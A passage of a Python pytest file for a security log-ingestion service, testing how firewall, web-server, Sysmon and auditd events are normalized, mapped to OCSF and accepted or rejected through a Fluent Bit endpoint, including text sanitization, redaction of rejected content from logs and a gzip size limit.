    assert event["parser_name"] == "linux_firewall_kernel"
    assert event["src_ip"] == "192.0.2.10"
    assert event["dst_ip"] == "198.51.100.20"
    assert event["src_port"] == 51000
    assert event["dst_port"] == 443
    assert event["protocol"] == "TCP"
    assert event["direction"] == "RECEIVE"
    assert event["firewall_action_class"] == "unknown"
    assert event["alert_eligible"] is True


def test_normalize_linux_ufw_kernel_firewall_log():
    event = normalize_event(
        {
            "source": "log",
            "source_type": "firewall",
            "platform": "generic",
            "channel": "linux-firewall",
            "message": (
                "[UFW BLOCK] IN=eth0 OUT= MAC=aa:bb SRC=192.0.2.10 "
                "DST=198.51.100.20 LEN=60 PROTO=TCP SPT=51000 DPT=443"
            ),
        }
    )

    assert event["parser_name"] == "linux_firewall_kernel"
    assert event["action"] == "blocked"
    assert event["direction"] == "RECEIVE"
    assert event["src_ip"] == "192.0.2.10"
    assert event["dst_port"] == 443


def test_normalize_fluent_bit_windows_firewall_w3c_parser_record():
    event = normalize_event(
        {
            "source_type": "firewall",
            "parser_name": "windows_firewall_w3c",
            "date": "2026-10-24",
            "time": "10:00:00",
            "action": "DROP",
            "protocol": "TCP",
            "src_ip": "192.0.2.91",
            "dst_ip": "192.0.2.10",
            "src_port": "51000",
            "dst_port": "445",
            "Message": "2026-10-24 10:00:00 DROP TCP 192.0.2.91 192.0.2.10 51000 445",
        }
    )

    assert event["source_type"] == "firewall"
    assert event["parser_name"] == "windows_firewall_w3c"
    assert event["src_ip"] == "192.0.2.91"
    assert event["dst_ip"] == "192.0.2.10"
    assert event["dst_port"] == 445
    assert event["action"] == "DROP"


def test_normalize_raw_windows_firewall_w3c_log_line():
    event = normalize_event(
        {
            "source_type": "firewall",
            "parser_name": "windows_firewall_w3c",
            "timestamp": "2026-10-24T10:00:00Z",
            "log": (
                "2026-10-24 10:00:00 DROP TCP 192.0.2.91 192.0.2.10 "
                "51000 445 60 - 0 0 8192 - - - RECEIVE 1234"
            ),
        }
    )

    assert event["source_type"] == "firewall"
    assert event["parser_name"] == "windows_firewall_w3c"
    assert event["src_ip"] == "192.0.2.91"
    assert event["dst_ip"] == "192.0.2.10"
    assert event["src_port"] == 51000
    assert event["dst_port"] == 445
    assert event["action"] == "DROP"
    assert event["direction"] == "RECEIVE"


def test_normalize_apache_nginx_combined_access_log():
    event = normalize_event(
        {
            "source": "web_server",
            "log": (
                '203.0.113.8 - alice [24/Oct/2026:10:00:00 +0000] '
                '"GET /login HTTP/1.1" 404 123 "-" "ExampleBrowser/1.0"'
            ),
        }
    )

    assert event["source_type"] == "web_server"
    assert event["src_ip"] == "203.0.113.8"
    assert event["user"] == "alice"
    assert event["http_method"] == "GET"
    assert event["url"] == "/login"
    assert event["http_status"] == 404
    assert event["bytes_out"] == 123
    assert event["level"] == "warning"
    assert event["parser_name"] == "web_access_combined"

    structured = normalize_event(
        {
            "source": "web_server",
            "timestamp": "2026-10-24T10:00:00Z",
            "remote_addr": "203.0.113.9",
            "request": "POST /submit HTTP/1.1",
            "status": 201,
            "bytes": 42,
            "user_agent": "ExampleClient/2.0",
        }
    )
    assert structured["parser_name"] == "web_server_json"
    assert structured["src_ip"] == "203.0.113.9"
    assert structured["http_method"] == "POST"
    assert structured["url"] == "/submit"

    iis = normalize_event(
        {
            "source": "web_server",
            "field_names": [
                "date", "time", "s-ip", "cs-method", "cs-uri-stem", "cs-uri-query",
                "s-port", "cs-username", "c-ip", "cs(User-Agent)", "cs(Referer)",
                "sc-status", "sc-bytes", "time-taken",
            ],
            "values": [
                "2026-10-24", "10:01:02", "198.51.100.5", "GET", "/home", "id=1",
                "443", "alice", "203.0.113.10", "ExampleBrowser/1.0", "-", "200", "512", "8",
            ],
        }
    )
    assert iis["parser_name"] == "iis_w3c"
    assert iis["hostname"] == "198.51.100.5"
    assert iis["src_ip"] == "203.0.113.10"
    assert iis["http_method"] == "GET"
    assert iis["url"] == "/home?id=1"
    assert iis["http_status"] == 200
    assert iis["bytes_out"] == 512
    assert structured["http_status"] == 201


def test_ocsf_adapter_maps_sysmon_process_create():
    event = normalize_event(
        {
            "EventID": 1,
            "timestamp": 1_800_000_000,
            "Message": (
                "Process Create:\n"
                "ProcessId: 4321\n"
                "Image: C:\\Windows\\System32\\powershell.exe\n"
                "CommandLine: powershell.exe -NoProfile\n"
                "User: DEMO\\analyst"
            ),
        },
        hostname="windows-host",
    )

    ocsf = to_ocsf(event)

    assert ocsf["class_uid"] == 1007
    assert ocsf["activity_id"] == 1
    assert ocsf["type_uid"] == 100701
    assert ocsf["time"] == 1_800_000_000_000
    assert ocsf["metadata"]["profiles"] == ["host"]
    assert ocsf["process"]["pid"] == 4321
    assert ocsf["process"]["user"]["name"] == "DEMO\\analyst"
    assert ocsf["actor"]["user"]["name"] == "DEMO\\analyst"
    assert ocsf["device"]["hostname"] == "windows-host"
    assert ocsf["device"]["type_id"] == 2


def test_ocsf_adapter_maps_fim_and_generic_log():
    file_event = {
        "source": "fim",
        "source_type": "fim",
        "event_time": 1_800_000_000,
        "hostname": "windows-host",
        "device_type_id": 2,
        "file_path": "C:\\Temp\\probe.txt",
        "change_type": "deleted",
        "user": "DEMO\\analyst",
    }
    fim = to_ocsf_file(file_event)
    generic = to_ocsf({
        "source": "log",
        "source_type": "log",
        "event_time": 1_800_000_000,
        "log": "Example Windows event",
        "level": "warning",
        "raw_event": {"EventID": 9001},
    })

    assert fim["class_uid"] == 1001
    assert fim["activity_id"] == 4
    assert fim["file"] == {
        "name": "probe.txt",
        "path": "C:\\Temp\\probe.txt",
        "type_id": 1,
    }
    assert fim["file"]["type_id"] == 1
    assert fim["actor"]["user"]["name"] == "DEMO\\analyst"
    assert fim["device"]["type_id"] == 2
    assert generic["class_uid"] == 0
    assert generic["category_uid"] == 0
    assert generic["metadata"]["profiles"] == ["host"]
    assert generic["message"] == "Example Windows event"
    assert generic["severity_id"] == 3
    assert "raw_data" not in generic
    assert "raw_event" not in generic["unmapped"]


def test_ocsf_uses_base_event_when_system_actor_is_unknown():
    process = normalize_event(
        {
            "EventID": 1,
            "timestamp": 1_800_000_000,
            "Message": (
                "Process Create:\n"
                "ProcessId: 4321\n"
                "Image: C:\\Windows\\System32\\powershell.exe"
            ),
        },
        hostname="windows-host",
    )

    ocsf = to_ocsf(process)

    assert ocsf["class_uid"] == 0
    assert "actor" not in ocsf


def test_fluent_bit_persists_normalized_and_ocsf_records(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(routes.database, "touch_agent", lambda *_args: None)
    retained = []
    monkeypatch.setattr(
        routes.database,
        "persist_direct_events",
        lambda _agent, _host, records, *_args: retained.extend(records) or [],
    )
    monkeypatch.setattr(routes, "analyze", lambda _batch, _event, **_kwargs: 0)

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "test-agent",
            "hostname": "windows-host",
        },
        json=[{"EventID": 9001, "Message": "Generic Windows event"}],
    )

    assert response.status_code == 200
    assert retained[0]["raw_event"]["EventID"] == 9001
    assert "raw_event" not in retained[0]["normalized_event"]
    assert retained[0]["ocsf_event"]["class_uid"] == 0
    assert "raw_data" not in retained[0]["ocsf_event"]


def test_fluent_bit_ingests_new_source_parsers(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(routes.database, "touch_agent", lambda *_args: None)
    retained = []
    monkeypatch.setattr(
        routes.database,
        "persist_direct_events",
        lambda _agent, _host, records, *_args: retained.extend(records) or [],
    )
    monkeypatch.setattr(routes, "analyze", lambda _batch, _event, **_kwargs: 0)

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "parser-agent",
            "hostname": "edge-host",
        },
        json=[
            {
                "source": "syslog",
                "message": "<34>1 2026-10-24T10:00:00Z log-host sshd 1234 AUTH - login failed",
            },
            {
                "source": "firewall",
                "src_ip": "192.0.2.10",
                "dst_ip": "198.51.100.20",
                "dst_port": 443,
                "protocol": "TCP",
                "action": "blocked",
            },
            {
                "source": "web_server",
                "log": '203.0.113.8 - alice [24/Oct/2026:10:00:00 +0000] "GET /login HTTP/1.1" 404 123',
            },
            {
                "source": "log",
                "platform": "linux",
                "channel": "linux-auditd",
                "timestamp": 1_800_000_000,
                "log": (
                    'type=EXECVE msg=audit(1800000000.001:456): argc=2 '
                    'a0="/usr/bin/whoami" a1="--all"'
                ),
            },
        ],
    )

    assert response.status_code == 200
    assert response.json() == {
        "received": 4,
        "accepted": 4,
        "rejected": 0,
        "alerts": 0,
        # The firewall rules only look at inbound traffic.
        "incomplete": 1,
        "missing_fields": {"firewall": ["Direction"]},
    }
    assert [record["source_type"] for record in retained] == [
        "syslog", "firewall", "web_server", "process",
    ]
    # Generic syslog messages are not necessarily network activity. Keep them
    # in Base Event until a more specific semantic parser identifies a class.
    assert [record["ocsf_event"]["class_uid"] for record in retained[:3]] == [
        0, 4001, 4002,
    ]
    assert [record["normalized_event"]["parser_name"] for record in retained] == [
        "syslog_rfc5424", "firewall_json", "web_access_combined", "auditd_execve",
    ]
    assert retained[3]["normalized_event"]["process_name"] == "/usr/bin/whoami"
    assert retained[3]["normalized_event"]["fields"]["Argv"] == [
        "/usr/bin/whoami", "--all",
    ]


def test_agent_ingestion_adds_host_and_actor_fields_for_ocsf(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(routes.database, "touch_agent", lambda *_args: None)
    retained = []
    monkeypatch.setattr(
        routes.database,
        "persist_direct_events",
        lambda _agent, _host, records, *_args: retained.extend(records) or [],
    )
    monkeypatch.setattr(routes, "analyze", lambda _batch, _event, **_kwargs: 0)

    response = client.post(
        "/api/events",
        headers={"X-API-Key": "test-api-key"},
        json={
            "agent_id": "test-agent",
            "hostname": "windows-host",
            "events": [
                {
                    "source": "process",
                    "ts": 1_800_000_000,
                    "log": "probe.exe",
                    "process_name": "probe.exe",
                    "pid": 4321,
                    "user": "DEMO\\analyst",
                    "action": "create",
                },
                {
                    "source": "fim",
                    "ts": 1_800_000_000,
                    "file_path": "C:\\Temp\\probe.txt",
                    "change_type": "created",
                    "user": "DEMO\\analyst",
                },
            ],
        },
    )

    assert response.status_code == 200
    assert retained[0]["ocsf_event"]["class_uid"] == 1007
    assert retained[0]["ocsf_event"]["actor"]["user"]["name"] == "DEMO\\analyst"
    assert retained[0]["ocsf_event"]["device"] == {
        "hostname": "windows-host",
        "type_id": 2,
    }
    assert retained[1]["ocsf_event"]["class_uid"] == 1001
    assert retained[1]["ocsf_event"]["file"]["type_id"] == 1
    assert response.status_code == 200


def test_fluent_bit_ingestion_requires_key(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")

    response = client.post(
        "/api/events/fluent-bit",
        headers={"agent-id": "a1", "hostname": "host-1"},
        json=[{"message": "ordinary event"}],
    )

    assert response.status_code == 401


def test_fluent_bit_ingestion_rejects_invalid_event(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    sensitive_event_text = "Windows event payload " * 100

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "a1",
            "hostname": "host-1",
        },
        json=[{"source": "unknown", "message": sensitive_event_text}],
    )

    assert response.status_code == 200
    assert sensitive_event_text not in response.text
    assert response.json()["accepted"] == 0
    assert response.json()["rejected"] == 1


def test_fluent_bit_ingestion_keeps_valid_records_and_counts_bad_records(
    monkeypatch, caplog
):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(routes.database, "touch_agent", lambda *_args: None)
    monkeypatch.setattr(routes, "analyze", lambda *_args, **_kwargs: 0)
    monkeypatch.setattr(routes, "_last_fluent_bit_rejection_log_at", None)
    saved = []
    monkeypatch.setattr(
        routes.database,
        "persist_direct_events",
        lambda _agent, _host, records, *_args: saved.extend(records) or [],
    )
    before_rejected = FLUENT_BIT_REJECTED_EVENTS._value.get()

    with caplog.at_level(logging.WARNING, logger="app.api.routes.router"):
        response = client.post(
            "/api/events/fluent-bit",
            headers={
                "X-API-Key": "test-api-key",
                "agent-id": "fluent-agent",
                "hostname": "fluent-host",
            },
            json=[
                {"message": "valid synthetic record one"},
                {"message": "UTF-16-shaped\u0000garbage"},
                {"message": "valid synthetic record two"},
            ],
        )

    assert response.status_code == 200
    assert response.json() == {
        "received": 2,
        "accepted": 2,
        "rejected": 1,
        "alerts": 0,
    }
    assert [record["normalized_event"]["log"] for record in saved] == [
        "valid synthetic record one",
        "valid synthetic record two",
    ]
    assert FLUENT_BIT_REJECTED_EVENTS._value.get() == before_rejected + 1
    assert "UTF-16-shaped" not in caplog.text
    assert "raw record content omitted" in caplog.text


@pytest.mark.parametrize(
    "bad_message",
    [
        "contains\u0000nul",
        "contains\u0001control",
        "contains\ud800surrogate",
    ],
)
def test_fluent_bit_ingestion_rejects_database_unsafe_text_per_record(
    monkeypatch, bad_message
):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    saved = []
    monkeypatch.setattr(
        routes.database,
        "persist_direct_events",
        lambda _agent, _host, records, *_args: saved.extend(records) or [],
    )

    headers = {
        "X-API-Key": "test-api-key",
        "agent-id": "fluent-agent",
        "hostname": "fluent-host",
    }
    if "\ud800" in bad_message:
        headers["Content-Type"] = "application/json"
        body = b'[{"message":"contains' + b"\\ud800" + b'surrogate"}]'
        response = client.post("/api/events/fluent-bit", headers=headers, content=body)
    else:
        response = client.post(
            "/api/events/fluent-bit",
            headers=headers,
            json=[{"message": bad_message}],
        )

    assert response.status_code == 200
    assert response.json()["accepted"] == 0
    assert response.json()["rejected"] == 1
    assert saved == []
    assert bad_message not in response.text


def test_fluent_bit_ingestion_accepts_gzip_request_body(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "gzip-check",
            "hostname": "gzip-check",
            "Content-Encoding": "gzip",
            "Content-Type": "application/json",
        },
        content=gzip.compress(b"[]"),
    )

    assert response.status_code == 200
    assert response.json()["accepted"] == 0


def test_gzip_request_body_over_decompressed_limit_is_rejected(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(
        main_module, "GZIP_MAX_DECOMPRESSED_BYTES", 4096, raising=False
    )
    saved = []
    monkeypatch.setattr(
        routes.database, "persist_direct_events", lambda _agent, _host, records, *_args: saved.extend(records) or []
    )
    # 64 KiB of JSON that compresses to a few hundred bytes.
    body = b"[" + b",".join([b'{"message":"' + b"a" * 60 + b'"}'] * 1000) + b"]"

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "gzip-check",
            "hostname": "gzip-check",
            "Content-Encoding": "gzip",
            "Content-Type": "application/json",
        },
        content=gzip.compress(body),
    )

    assert response.status_code == 413
    assert saved == []


def test_gzip_request_body_within_limit_is_still_accepted(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(
        main_module, "GZIP_MAX_DECOMPRESSED_BYTES", 4096, raising=False
    )

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "gzip-check",
            "hostname": "gzip-check",
            "Content-Encoding": "gzip",
            "Content-Type": "application/json",
        },
        content=gzip.compress(b"[]"),
    )

    assert response.status_code == 200


def test_first_fluent_bit_rejection_is_logged_soon_after_boot(monkeypatch, caplog):
    # time.monotonic() counts from boot, so it can be under the 60 s log
    # interval on a freshly started host. The first rejection must still log.
    monkeypatch.setattr(routes, "_last_fluent_bit_rejection_log_at", None)
    monkeypatch.setattr(routes.time, "monotonic", lambda: 5.0)

    with caplog.at_level(logging.WARNING, logger="app.api.routes.router"):
        routes._record_fluent_bit_rejections(1)

    assert any(
        "Rejected 1 Fluent Bit event record" in record.getMessage()
        for record in caplog.records
    )


def test_fluent_bit_rejection_warning_is_rate_limited(monkeypatch, caplog):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(routes, "_last_fluent_bit_rejection_log_at", None)
    monkeypatch.setattr(routes.database, "persist_direct_events", lambda *_args: [])

    with caplog.at_level(logging.WARNING, logger="app.api.routes.router"):
        for marker in ("first private payload", "second private payload"):
            client.post(
                "/api/events/fluent-bit",
                headers={
                    "X-API-Key": "test-api-key",
                    "agent-id": "fluent-agent",
                    "hostname": "fluent-host",
                },
                json=[{"message": marker + "\u0000"}],
            )

    warnings = [
        record for record in caplog.records
        if record.name == "app.api.routes.router"
        and "Rejected" in record.getMessage()
    ]
    assert len(warnings) == 1
    assert "private payload" not in caplog.text


def test_fluent_bit_ingestion_returns_client_error_for_unparseable_json(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "fluent-agent",
            "hostname": "fluent-host",
            "Content-Type": "application/json",
        },
        content=b"not-json",
    )

    assert response.status_code in {400, 422}


def test_detection_engine_matches_event_log(monkeypatch):
    saved = []
    monkeypatch.setattr(detection_engine, "save_alert", lambda *args: saved.append(args))
    batch = Batch(
        agent_id="a1",
        hostname="host-1",
        events=[{"source": "log", "platform": "linux", "log": "Failed password for root from 192.0.2.1"}],
    )

    count = detection_engine.analyze(batch, batch.events[0])

    assert count == 1
    assert saved[0][3:6] == (1001, 3, "SSH authentication failed")
